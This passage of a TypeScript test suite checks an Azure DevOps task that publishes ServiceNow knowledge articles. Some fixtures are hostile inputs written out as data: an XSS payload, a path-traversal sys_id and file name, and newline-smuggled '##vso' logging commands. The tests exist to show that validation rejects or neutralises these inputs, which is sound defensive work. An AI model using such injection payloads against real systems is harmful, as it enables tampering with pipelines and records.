        // deleteAttachment (unlike uploadAttachment) previously had no retry of
        // its own -- syncImageAttachment now wraps that specific call in
        // withRetry too, giving the delete step the same transient-failure
        // resilience as the upload step, without re-running the (already
        // succeeded) upload on a delete retry.
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, {
            result: [{ sys_id: '01d01d01d01d01d01d01d01d01d01d01', file_name: 'd.png', hash: 'DIFFERENT-HASH' }],
        });
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: 'feedfacefeedfacefeedfacefeedface' } });
        nock(BASE_URL)
            .delete('/api/now/attachment/01d01d01d01d01d01d01d01d01d01d01')
            .reply(503, { error: 'busy' });
        nock(BASE_URL)
            .delete('/api/now/attachment/01d01d01d01d01d01d01d01d01d01d01')
            .reply(204);

        const html = '<p><img src="./images/d.png"></p>';
        const result = await processArticleImages(INSTANCE, HEADERS, 'art1', html, baseDir, false, () => { });
        assert.strictEqual(result.uploaded, 1);
        assert.ok(result.html.includes('feedfacefeedfacefeedfacefeedface'));
    });

    it('#606: aborts the publish when ServiceNow returns a hostile (non-hex) sys_id for an uploaded image', async () => {
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, { result: [] });
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: '"><img src=x onerror=alert(1)>' } });

        const html = '<p><img src="./images/d.png"></p>';
        await assert.rejects(
            () => processArticleImages(INSTANCE, HEADERS, 'art1', html, baseDir, false, () => { }),
            /not a 32-character hex GUID|AttachmentSysIdInvalid/,
        );
    });

    it('security: a hostile (path-traversal) sys_id in a list-attachments response never reaches the DELETE call', async () => {
        // The existing attachment's sys_id is a path-traversal payload aimed at
        // attachments.ts's deleteAttachment URL sink
        // (.../api/now/attachment/<sys_id>): if it were used unvalidated, the
        // DELETE would hit an attacker-chosen table/record instead of the
        // intended attachment. Deliberately no upload or delete interceptor is
        // registered below -- if listArticleAttachments's own trust-boundary
        // validation didn't fail closed first, syncImageAttachment would go on
        // to call the (unmocked) upload and delete endpoints and nock would
        // reject the request for a DIFFERENT reason (no matching interceptor,
        // net connect disabled) instead of the expected validation error,
        // which would fail this assertion.
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, {
            result: [{
                sys_id: 'x/../table/kb_knowledge/deadbeefdeadbeefdeadbeefdeadbeef',
                file_name: 'd.png',
                hash: 'DIFFERENT-HASH',
            }],
        });

        const html = '<p><img src="./images/d.png"></p>';
        await assert.rejects(
            () => processArticleImages(INSTANCE, HEADERS, 'art1', html, baseDir, false, () => { }),
            /not a 32-character hex GUID|AttachmentSysIdInvalid/,
        );
    });
});

// ---------------------------------------------------------------------------
// manifest
// ---------------------------------------------------------------------------

function tmpDir(): string {
    return fs.mkdtempSync(nodePath.join(os.tmpdir(), 'kbmanifest-'));
}

describe('manifest.readFrontMatterKey', () => {
    function tmpMd(content: string): string {
        const p = nodePath.join(tmpDir(), 'doc.md');
        fs.writeFileSync(p, content, 'utf8');
        return p;
    }

    it('extracts the kb-key value from front matter', () => {
        assert.strictEqual(manifest.readFrontMatterKey(tmpMd('---\ntitle: X\nkb-key: my-key\n---\n# Body\n')), 'my-key');
    });

    it('strips surrounding quotes from the key', () => {
        assert.strictEqual(manifest.readFrontMatterKey(tmpMd('---\nkb-key: "quoted-key"\n---\nBody\n')), 'quoted-key');
    });

    it('throws when there is no front matter', () => {
        assert.throws(() => manifest.readFrontMatterKey(tmpMd('# No front matter\n')), /No YAML front-matter/);
    });

    it('throws when kb-key is missing', () => {
        assert.throws(() => manifest.readFrontMatterKey(tmpMd('---\ntitle: X\n---\nBody\n')), /No 'kb-key:'/);
    });

    it('throws when the file cannot be read', () => {
        assert.throws(() => manifest.readFrontMatterKey('/no/such/file-xyz.md'), /Error reading/);
    });
});

describe('manifest.appendToManifest', () => {
    it('creates a new manifest file with the entry', () => {
        const p = nodePath.join(tmpDir(), 'kb-manifest.json');
        manifest.appendToManifest(p, { sys_id: 'a1' });
        assert.deepStrictEqual(JSON.parse(fs.readFileSync(p, 'utf8')), [{ sys_id: 'a1' }]);
    });

    it('appends to an existing manifest', () => {
        const p = nodePath.join(tmpDir(), 'kb-manifest.json');
        fs.writeFileSync(p, JSON.stringify([{ sys_id: 'a1' }]), 'utf8');
        manifest.appendToManifest(p, { sys_id: 'a2' });
        const written = JSON.parse(fs.readFileSync(p, 'utf8'));
        assert.strictEqual(written.length, 2);
        assert.strictEqual(written[1].sys_id, 'a2');
    });

    it('recovers from a corrupt existing manifest', () => {
        const p = nodePath.join(tmpDir(), 'kb-manifest.json');
        fs.writeFileSync(p, 'not json', 'utf8');
        manifest.appendToManifest(p, { sys_id: 'a1' });
        assert.deepStrictEqual(JSON.parse(fs.readFileSync(p, 'utf8')), [{ sys_id: 'a1' }]);
    });

    for (const content of ['{"sys_id":"a0"}', '"text"', 'null', '7']) {
        it(`#1395: recovers from a manifest that holds ${content} instead of a list, and keeps a copy of it`, () => {
            const dir = tmpDir();
            const p = nodePath.join(dir, 'kb-manifest.json');
            fs.writeFileSync(p, content, 'utf8');
            manifest.appendToManifest(p, { sys_id: 'a1' });
            assert.deepStrictEqual(JSON.parse(fs.readFileSync(p, 'utf8')), [{ sys_id: 'a1' }]);
            const backups = fs.readdirSync(dir).filter(name => name.endsWith('.bak'));
            assert.deepStrictEqual(backups.map(name => fs.readFileSync(nodePath.join(dir, name), 'utf8')), [content]);
        });
    }

    it('#564: surfaces a manifest write failure as a pipeline warning (tasks.warning) without throwing', () => {
        // A path inside a directory that does not exist makes writeFileSync throw
        // (ENOENT) on every platform without touching the corrupt-manifest branch.
        const p = nodePath.join(tmpDir(), 'no-such-subdir', 'kb-manifest.json');
        assert.doesNotThrow(() => manifest.appendToManifest(p, { sys_id: 'a1' }));
        assert.ok(
            capturedWarnings.some(w => /ManifestWriteFailed|Could not write manifest/.test(w)),
            `expected the manifest-write failure to surface via tasks.warning: ${capturedWarnings}`,
        );
    });
});

describe('manifest.emitArticleOutput / findKbArticleJson', () => {
    const article = {
        sys_id: 'sys-1',
        number: 'KB0001',
        kb_knowledge_base: 'kb-1',
        short_description: 'Title',
        workflow_state: 'published',
        author: 'alice',
    };

    it('appends to the manifest path when provided', () => {
        const p = nodePath.join(tmpDir(), 'manifest.json');
        manifest.emitArticleOutput(article, 'my-key', p, 'kb-1');
        const written = JSON.parse(fs.readFileSync(p, 'utf8'));
        assert.strictEqual(written[0].sys_id, 'sys-1');
        assert.strictEqual(written[0].source_key, 'my-key');
    });

    it('#693: echoes a placeholder (not the raw value) for a sys_id that fails the ServiceNow format check, while the manifest file entry keeps the real value', () => {
        const originalWrite = process.stdout.write;
        const written: string[] = [];
        process.stdout.write = ((chunk: string) => { written.push(chunk); return true; }) as typeof process.stdout.write;
        try {
            const p = nodePath.join(tmpDir(), 'manifest-invalid-sysid.json');
            // 'sys-1' (this suite's fixture) is not a 32-hex ServiceNow sys_id.
            manifest.emitArticleOutput(article, 'my-key', p, 'kb-1');
            assert.ok(written.some((line) => line.includes('(invalid-sys_id)')), `expected the echoed line to use the placeholder: ${written}`);
            assert.ok(!written.some((line) => line.includes('sys_id=sys-1')), `expected the raw sys_id to NOT be echoed: ${written}`);
            const manifestEntry = JSON.parse(fs.readFileSync(p, 'utf8'))[0];
            assert.strictEqual(manifestEntry.sys_id, 'sys-1', 'the manifest FILE entry must still keep the real sys_id');
        } finally {
            process.stdout.write = originalWrite;
        }
    });

    it('#693: neutralizes an embedded newline in sourceKey/number so a fake logging command cannot be smuggled into the echoed line', () => {
        const originalWrite = process.stdout.write;
        const written: string[] = [];
        process.stdout.write = ((chunk: string) => { written.push(chunk); return true; }) as typeof process.stdout.write;
        try {
            const p = nodePath.join(tmpDir(), 'manifest-newline.json');
            const hostileSourceKey = 'my-key\n##vso[task.complete result=Failed]forced failure';
            manifest.emitArticleOutput({ ...article, number: 'KB0001\n##vso[task.setvariable variable=evil]1' }, hostileSourceKey, p, 'kb-1');
            // Isolate the single ##[manifest] write chunk -- other, unrelated
            // stdout writes in the same call (tasks.warning/console.log) also
            // legitimately contain their own ##vso[...] sequences elsewhere in
            // the captured stream, so the check must be scoped to this one chunk.
            const manifestLines = written.filter((chunk) => chunk.includes('##[manifest]'));
            assert.strictEqual(manifestLines.length, 1, `expected exactly one ##[manifest] write: ${JSON.stringify(written)}`);
            const manifestLine = manifestLines[0];
            assert.ok(!manifestLine.includes('\n##vso'), `expected no embedded newline+##vso to survive within the manifest line itself: ${JSON.stringify(manifestLine)}`);
            assert.ok(!manifestLine.includes('##vso['), `the agent also accepts a marker in the middle of a line: ${JSON.stringify(manifestLine)}`);
            assert.strictEqual((manifestLine.match(/\n/g) ?? []).length, 1, `expected exactly one trailing newline in the manifest line: ${JSON.stringify(manifestLine)}`);
        } finally {
            process.stdout.write = originalWrite;
        }
    });

    it('writes a legacy KB<number>.json file and finds it (no manifest path)', () => {
        const cwd = process.cwd();
        process.chdir(tmpDir());
        try {
            manifest.emitArticleOutput(article, undefined, undefined, undefined);
            assert.ok(fs.existsSync('KB0001.json'), 'legacy json file should exist');
            const found = manifest.findKbArticleJson();
            assert.ok(found);
            assert.strictEqual(found!['article_id'], 'sys-1');
        } finally {
            process.chdir(cwd);
        }
    });

    it('#564: surfaces a legacy KB-json write failure as a pipeline warning (tasks.warning) without throwing', () => {
        const cwd = process.cwd();
        process.chdir(tmpDir());
        try {
            // Pre-create a DIRECTORY at the target name so writeFileSync throws
            // (EISDIR) on every platform. The previous fixture used a number
            // containing a path separator ('no-such-dir/KB0001') to force ENOENT,
            // but a separator-bearing number is now rejected before the write --
            // it can never reach writeFileSync, so it would no longer exercise
            // the failure path this test exists for. The assertion is unchanged.
            fs.mkdirSync('KB0001.json');
            assert.doesNotThrow(() => manifest.outputArticleInfoToJson(article));
            assert.ok(
                capturedWarnings.some(w => /ArticleInfoSaveFailed|Error saving article information/.test(w)),
                `expected the KB-json save failure to surface via tasks.warning: ${capturedWarnings}`,
            );
        } finally {
            process.chdir(cwd);
        }
    });

    it('a ServiceNow article number that is not a safe file name cannot steer the legacy KB-json write', () => {
        const cwd = process.cwd();
        const dir = tmpDir();
        process.chdir(dir);
        try {
            manifest.outputArticleInfoToJson({ ...article, number: '../escaped' });
            assert.ok(!fs.existsSync(`${dir}/../escaped.json`), 'the write must not escape the working directory');
            assert.ok(fs.existsSync('article_info.json'), 'it must fall back to the in-directory default name');
            assert.ok(
                capturedWarnings.some(w => /is not a safe file name/.test(w)),
                `expected the rejected article number to surface via tasks.warning: ${capturedWarnings}`,
            );
        } finally {
            process.chdir(cwd);
        }
    });

    it('findKbArticleJson returns null when no article json is present', () => {
        const cwd = process.cwd();
        process.chdir(tmpDir());
        try {
            assert.strictEqual(manifest.findKbArticleJson(), null);
        } finally {
            process.chdir(cwd);
        }
    });

    it('#1113: warns (does not silently swallow) a non-ENOENT readdirSync failure, distinguishing it from "no KB JSON found"', () => {
        const originalReaddir = fs.readdirSync;
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
        (fs as any).readdirSync = () => {
            const err = new Error('EACCES: permission denied') as NodeJS.ErrnoException;
            err.code = 'EACCES';
            throw err;
        };
        try {
            assert.strictEqual(manifest.findKbArticleJson(), null, 'still falls back to null so the caller proceeds without a legacy KB JSON');
            assert.ok(
                capturedWarnings.some((w) => /KbArticleJsonScanFailed|Could not scan the working directory/.test(w)),
                `expected the non-ENOENT readdirSync failure to surface via tasks.warning: ${capturedWarnings}`,
            );
        } finally {
            // eslint-disable-next-line @typescript-eslint/no-explicit-any
            (fs as any).readdirSync = originalReaddir;
        }
    });

    it('#1113: an ENOENT readdirSync failure (legitimately absent) does not warn', () => {
        const originalReaddir = fs.readdirSync;
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
        (fs as any).readdirSync = () => {
            const err = new Error('ENOENT: no such file or directory') as NodeJS.ErrnoException;
            err.code = 'ENOENT';
            throw err;
        };
        try {
            assert.strictEqual(manifest.findKbArticleJson(), null);
            assert.strictEqual(capturedWarnings.length, 0, `expected no warning for the legitimately-absent case: ${capturedWarnings}`);
        } finally {
            // eslint-disable-next-line @typescript-eslint/no-explicit-any
            (fs as any).readdirSync = originalReaddir;
        }
    });

    it('#449: ignores a non-matching *.json file even if it has an article_id key', () => {
        // findKbArticleJson must only consider filenames matching this task's own
        // legacy-writer convention (KB<number>.json / article_info.json) — not any
        // arbitrary *.json an earlier build step could have dropped in cwd.
        const cwd = process.cwd();
        const dir = tmpDir();
        process.chdir(dir);
        try {
            fs.writeFileSync('rogue.json', JSON.stringify({ article_id: 'rogue-sys-id' }));
            assert.strictEqual(manifest.findKbArticleJson(), null, 'a non-KB-named json file must be ignored');
        } finally {
            process.chdir(cwd);
        }
    });

    it('#449: picks the most recently modified match when multiple KB article json files exist', () => {
        const cwd = process.cwd();
        const dir = tmpDir();
        process.chdir(dir);
        try {
            fs.writeFileSync('KB0001.json', JSON.stringify({ article_id: 'older-sys-id' }));
            const olderTime = new Date(Date.now() - 60_000);
            fs.utimesSync('KB0001.json', olderTime, olderTime);
            fs.writeFileSync('KB0002.json', JSON.stringify({ article_id: 'newer-sys-id' }));
            const found = manifest.findKbArticleJson();
            assert.ok(found);
            assert.strictEqual(found!['article_id'], 'newer-sys-id');
        } finally {
            process.chdir(cwd);
        }
    });
});

// ---------------------------------------------------------------------------
// servicenow-http (the hardened raw-https client that replaced axios)
// ---------------------------------------------------------------------------

describe('servicenow-http.snRequest', () => {
    it('rejects a non-HTTPS URL (refuses to send credentials in cleartext)', async () => {
        await assert.rejects(
            snRequest('GET', 'http://insecure.example.com/api', { headers: { Authorization: 'Bearer x' } }),
            /non-HTTPS/,
        );
    });

    it('rejects an invalid URL', async () => {
        await assert.rejects(snRequest('GET', 'not a url'), /Invalid ServiceNow URL/);
    });

    it('rejects a non-2xx response', async () => {
        nock(BASE_URL).get('/api/now/table/kb_knowledge/missing').reply(404, { error: 'not found' });
        await assert.rejects(
            snRequest('GET', `${BASE_URL}/api/now/table/kb_knowledge/missing`, { headers: HEADERS }),
            /failed with status 404/,
        );
    });

    it('sends query params and parses the JSON result', async () => {
        nock(BASE_URL).get('/api/now/table/kb_category').query({ sysparm_limit: '1' })
            .reply(200, { result: [{ sys_id: 'c1' }] });
        const res = await snRequest('GET', `${BASE_URL}/api/now/table/kb_category`, {
            headers: HEADERS, params: { sysparm_limit: '1' },
        });
        assert.strictEqual(res.status, 200);
        assert.deepStrictEqual(res.data.result, [{ sys_id: 'c1' }]);
    });

    it('sends a form-urlencoded body', async () => {
        nock(BASE_URL).post('/oauth_token.do', 'grant_type=client_credentials')
            .reply(200, { access_token: 'tok' });
        const res = await snRequest('POST', `${BASE_URL}/oauth_token.do`, {
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: 'grant_type=client_credentials',
        });
        assert.strictEqual(res.data.access_token, 'tok');
    });

    it('rejects and destroys the request when the response body exceeds the byte cap', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/big')
            .reply(200, 'x'.repeat(11 * 1024 * 1024));
        await assert.rejects(
            snRequest('GET', `${BASE_URL}/api/now/table/kb_knowledge/big`, { headers: HEADERS }),
            /exceeded \d+ bytes/,
        );
    });

    it('accepts a response at exactly the response-size guard boundary (#756)', async () => {
        // MAX_RESPONSE_BYTES is 10 MiB and the guard rejects only when the accumulated
        // body is strictly greater than the cap, so a response of EXACTLY 10 MiB must be
        // accepted (not destroyed) -- the symmetric companion to the over-limit reject test
        // above. Mirrors the boundary-accept test the http-client.ts / https-client.ts family
        // carries; servicenow-http.ts is the hand-tracked (non-parity-family) third credential
        // transport, so it needs its own copy.
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/atcap')
            .reply(200, 'x'.repeat(10 * 1024 * 1024));
        const res = await snRequest('GET', `${BASE_URL}/api/now/table/kb_knowledge/atcap`, { headers: HEADERS });
        assert.strictEqual(res.status, 200);
    });

    it('rejects when the socket times out (server accepts the connection but never responds)', async function () {
        // nock's mock socket doesn't independently fire req.setTimeout() timers, so
        // this exercises the real Node socket-timeout path against a raw TCP listener
        // that accepts the connection (so the TLS handshake never completes) and never
        // writes anything back. nock patches the http/https modules globally even for
        // allow-listed hosts, which can race with a mid-handshake socket destroy, so
        // fully restore the real modules for the lifetime of this one test.
        nock.restore();
        const server = net.createServer(() => { /* accept and stall */ });
        try {
            await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
            const port = (server.address() as net.AddressInfo).port;
            await assert.rejects(
                snRequest('GET', `https://127.0.0.1:${port}/x`, { headers: HEADERS, timeoutMs: 50 }),
                /timed out after 50ms/,
            );
        } finally {
            server.close();
            nock.activate();
            nock.disableNetConnect();
        }
    });
});

// ---------------------------------------------------------------------------
// index.ts — full-task tests (instance-name SSRF / credential-redirection guard)
// ---------------------------------------------------------------------------

describe('PublishKbArticle full-task: instance SSRF guard', () => {
    before(() => {
        // MockTestRunner shells out to node; point it at the current interpreter.
        (ttm.MockTestRunner.prototype as unknown as { getNodePath: () => string }).getNodePath = function () {
            return process.execPath;
        };
    });

    function runValidations(validator: () => void, tr: ttm.MockTestRunner) {
        try {
            validator();
        } catch (error) {
            console.log('STDERR', tr.stderr);
            console.log('STDOUT', tr.stdout);
            throw error;
        }
    }

    it('InstanceSsrfEmbeddedHostReject — an embedded-host instance value is rejected before any network client runs', async () => {
        const tp = nodePath.join(__dirname, 'InstanceSsrfEmbeddedHostReject.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.failed, 'task should have failed');
            assert.ok(
                tr.errorIssues.some((e) => /Invalid ServiceNow instance|InvalidInstance/.test(e)),
                `error should mention the invalid instance: ${tr.errorIssues}`,
            );
            assert.ok(!/NETWORK_CALLED/.test(tr.stdout + tr.errorIssues.join('\n')), 'no network client should have been invoked');
        }, tr);
    });

    it('InstanceSsrfDotDotReject — a slash/dot-dot instance value is rejected before any network client runs', async () => {
        const tp = nodePath.join(__dirname, 'InstanceSsrfDotDotReject.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.failed, 'task should have failed');
            assert.ok(
                tr.errorIssues.some((e) => /Invalid ServiceNow instance|InvalidInstance/.test(e)),
                `error should mention the invalid instance: ${tr.errorIssues}`,
            );
            assert.ok(!/NETWORK_CALLED/.test(tr.stdout + tr.errorIssues.join('\n')), 'no network client should have been invoked');
        }, tr);
    });

    it('InstanceValidProceeds — a well-formed instance name passes the guard and the task proceeds', async () => {
        const tp = nodePath.join(__dirname, 'InstanceValidProceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.strictEqual(tr.errorIssues.length, 0, `should have no error issues: ${tr.errorIssues}`);
        }, tr);
    });

    it('DryRunGetArticleAuthErrorWarns — a genuine auth failure fetching the current article warns instead of being silently normalized (audit id27/#727)', async () => {
        const tp = nodePath.join(__dirname, 'DryRunGetArticleAuthErrorWarns.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'a dry run should still succeed even when the current-state lookup fails');
            assert.ok(
                tr.warningIssues.some((w) => w.includes('DryRunGetArticleFailed') || w.includes('Unauthorized')),
                `should have warned about the real (non-404) getArticle failure: ${tr.warningIssues}`,
            );
        }, tr);
    });

    it('SourceKeyMissFallsBackToJson — a source-key miss falls through to the KB*.json lookup instead of creating a duplicate', async () => {
        const tp = nodePath.join(__dirname, 'SourceKeyMissFallsBackToJson.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(/json-art-999/.test(tr.stdout), `plan should target the article resolved from JSON fallback: ${tr.stdout}`);
            assert.ok(!/CREATE new article/.test(tr.stdout), `a source-key miss must not plan a create when a KB*.json exists: ${tr.stdout}`);
        }, tr);
    });

    // A miss used to leave no trace: the log went straight from the task banner
    // to the KB*.json lookup, so nothing showed that the key had been tried.
    it('SourceKeyMissFallsBackToJson — the log says the source key matched no article before the fallback runs', async () => {
        const tp = nodePath.join(__dirname, 'SourceKeyMissFallsBackToJson.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            const miss = tr.stdout.search(/SourceKeyNotMatched existing-module-key|No article carries source key 'existing-module-key'/);
            const fallback = tr.stdout.search(/LookingForKbJson|Looking for KB article JSON file/);
            assert.ok(miss >= 0, `the miss should be logged with the key that was tried: ${tr.stdout}`);
            assert.ok(fallback > miss, `the miss should be logged before the KB*.json fallback: ${tr.stdout}`);
        }, tr);
    });

    it('SourceKeyHitIsLogged — the log names the article the source key matched', async () => {
        const tp = nodePath.join(__dirname, 'SourceKeyHitIsLogged.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(
                /SourceKeyMatched my-module-key key-art-123|Source key 'my-module-key' matched article key-art-123/.test(tr.stdout),
                `the hit should be logged with the key and the article it resolved to: ${tr.stdout}`,
            );
            assert.ok(/matched existing article key-art-123/.test(tr.stdout), `the plan should target the matched article: ${tr.stdout}`);
            assert.ok(!/LookingForKbJson|Looking for KB article JSON file/.test(tr.stdout), `a hit must not fall through to the KB*.json lookup: ${tr.stdout}`);
        }, tr);
    });
});

// ===========================================================================
// PublishKbArticle full-task: real (non-dry-run) execution paths
//
// Every scenario above hardcodes dryRun=true (or reaches an early return
// before dryRun is even checked). executeCreateOrUpdate()'s real POST/PATCH
// branches, the image-upload phase, kbId='list' mode, and the
// serviceConnection-derived OAuth wiring in resolveAuth() were therefore
// never exercised by any test -- a regression in any of them would be caught
// by neither a test nor the coverage gate (#25/#36).
// ===========================================================================
describe('PublishKbArticle full-task: real (non-dry-run) execution paths', () => {
    before(() => {
        (ttm.MockTestRunner.prototype as unknown as { getNodePath: () => string }).getNodePath = function () {
            return process.execPath;
        };
    });

    function runValidations(validator: () => void, tr: ttm.MockTestRunner) {
        try {
            validator();
        } catch (error) {
            console.log('STDERR', tr.stderr);
            console.log('STDOUT', tr.stdout);
            throw error;
        }
    }

    it('RealCreateSucceeds — dryRun=false with no articleId performs a real create', async () => {
        const tp = nodePath.join(__dirname, 'RealCreateSucceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(
                tr.stdout.includes('##[MOCK] createKnowledgeArticle called with instance=my-valid-instance kbId=kb-123 title=Brand New Article author=jdoe'),
                `createKnowledgeArticle should receive the task inputs correctly threaded through: ${tr.stdout}`,
            );
            assert.ok(
                tr.stdout.includes('##vso[task.setvariable variable=kbArticleId;isOutput=true;issecret=false;]new-sys-id'),
                `kbArticleId output variable should be set from the created article: ${tr.stdout}`,
            );
            assert.ok(/Article Number: KB0099|ArticleNumberLine KB0099/.test(tr.stdout), `should log the created article number: ${tr.stdout}`);
        }, tr);
    });

    it('RealCreateSanitizesHtmlBody — dryRun=false publishes allowlist-sanitized content, not the raw htmlFile bytes (#820)', async () => {
        const tp = nodePath.join(__dirname, 'RealCreateSanitizesHtmlBody.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(
                tr.stdout.includes('contentSanitized=true'),
                `<marquee>, which the denylist alone would have let through, must be stripped before publish: ${tr.stdout}`,
            );
            assert.ok(
                tr.stdout.includes('stylePreserved=true'),
                `the legitimate head <style> theme must survive the body-only sanitization: ${tr.stdout}`,
            );
            assert.ok(/Real content/.test(tr.stdout), `benign content must still be published: ${tr.stdout}`);
        }, tr);
    });

    it('RealUpdateSucceeds — dryRun=false with an existing articleId + content performs a real update', async () => {
        const tp = nodePath.join(__dirname, 'RealUpdateSucceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(
                tr.stdout.includes('##[MOCK] updateKnowledgeArticle called with instance=my-valid-instance articleId=existing-art-id title=Updated Title'),
                `updateKnowledgeArticle should receive the task inputs correctly threaded through: ${tr.stdout}`,
            );
            assert.ok(
                tr.stdout.includes('##vso[task.setvariable variable=kbArticleId;isOutput=true;issecret=false;]existing-art-id'),
                `kbArticleId output variable should be set from the updated article: ${tr.stdout}`,
            );
            assert.ok(/Article Number: KB0050|ArticleNumberLine KB0050/.test(tr.stdout), `should log the updated article number: ${tr.stdout}`);
        }, tr);
    });

    it('RealWorkflowOnlySucceeds — dryRun=false with only workflowState performs a real workflow-state change', async () => {
        const tp = nodePath.join(__dirname, 'RealWorkflowOnlySucceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(
                tr.stdout.includes('##vso[task.setvariable variable=kbWorkflowState;isOutput=true;issecret=false;]published'),
                `kbWorkflowState output variable should reflect the new state: ${tr.stdout}`,
            );
            assert.ok(/Changing workflow state to 'publish'|ChangingWorkflowState publish/.test(tr.stdout), `should log the workflow-only path was taken: ${tr.stdout}`);
        }, tr);
    });

    it('RealUploadImagesSucceeds — uploadImages=true runs the image-upload phase and rewrites the body', async () => {
        const tp = nodePath.join(__dirname, 'RealUploadImagesSucceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(/Rewrote 1 image reference\(s\) to ServiceNow attachments|ImagesRewritten 1/.test(tr.stdout), `should log the image-upload result: ${tr.stdout}`);
            assert.ok(tr.stdout.includes('##[MOCK] updateArticleBody called with text:'), `updateArticleBody should have been called with the rewritten body: ${tr.stdout}`);
        }, tr);
    });

    it('RealListKbSucceeds — kbId=list lists knowledge bases and returns before any create/update logic', async () => {
        const tp = nodePath.join(__dirname, 'RealListKbSucceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(tr.stdout.includes('IT Knowledge Base'), `should list the mocked knowledge base: ${tr.stdout}`);
            assert.ok(tr.stdout.includes('kb-sys-1'), `should include the KB sys_id: ${tr.stdout}`);
            assert.ok(tr.stdout.includes('Hostile # #vso[task.complete result=Failed]x'), `a title must not act as a logging command: ${tr.stdout}`);
        }, tr);
    });

    it('RealServiceConnectionOAuthSucceeds — auth resolved via serviceConnection (OAuth scheme) instead of inline inputs', async () => {
        const tp = nodePath.join(__dirname, 'RealServiceConnectionOAuthSucceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(
                tr.stdout.includes('##[MOCK] getOAuthToken called with instance=sc-instance clientId=sc-client-id clientSecret=sc-client-secret'),
                `resolveAuth should have derived instance/clientId/clientSecret from the service connection endpoint: ${tr.stdout}`,
            );
        }, tr);
    });

    // The agent passes authType's task.json default ('oauth') to a run that never set
    // it. With a Basic-scheme connection, that default must not displace the
    // connection's scheme.
    it('RealServiceConnectionBasicSucceeds — a Basic-scheme service connection is used as Basic even when authType carries its oauth default', async () => {
        const tp = nodePath.join(__dirname, 'RealServiceConnectionBasicSucceeds.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.succeeded, 'task should have succeeded');
            assert.ok(
                tr.stdout.includes('##[MOCK] getAuthHeaders called with type=basic username=sc-user'),
                `resolveAuth should have taken the Basic scheme and username from the service connection: ${tr.stdout}`,
            );
            assert.ok(!tr.stdout.includes('getOAuthToken called'), `no OAuth token request should be made for a Basic connection: ${tr.stdout}`);
        }, tr);
    });

    // #771: resolveAuth() masks clientSecret/password at the point of read, before
    // the instance-required/instance-format checks that can throw ahead of the
    // deferred tasks.setSecret() calls inside getOAuthToken()/basicAuthHeader().
    // Provide an inline clientSecret but omit `instance` so resolveAuth reads and
    // masks the secret, then throws InstanceRequired BEFORE getOAuthToken is ever
    // invoked -- this must fail against the pre-#771 code (which only masked
    // clientSecret inside getOAuthToken/basicAuthHeader, never reached here) and
    // pass now that the point-of-read masking exists.
    it('ClientSecretMaskedBeforeInstanceThrow — resolveAuth masks an inline clientSecret at the point of read, before the missing-instance check throws (#771)', async () => {
        const tp = nodePath.join(__dirname, 'ClientSecretMaskedBeforeInstanceThrow.js');
        const tr: ttm.MockTestRunner = new ttm.MockTestRunner(tp);
        await tr.runAsync();
        runValidations(() => {
            assert.ok(tr.failed, 'task should have failed');
            assert.ok(
                tr.errorIssues.some((e) => /instance is required|InstanceRequired/i.test(e)),
                `error should mention the missing instance: ${tr.errorIssues}`,
            );
            assert.ok(
                tr.stdout.includes('##vso[task.setsecret]super-secret-oauth-value'),
                `clientSecret should already be masked even though resolveAuth throws before getOAuthToken is ever called: ${tr.stdout}`,
            );
            assert.ok(!/NETWORK_CALLED/.test(tr.stdout + tr.errorIssues.join('\n')), 'no network client should have been invoked');
        }, tr);
    });

    // #1105 class rows (credential-capable input read through task-lib's logging
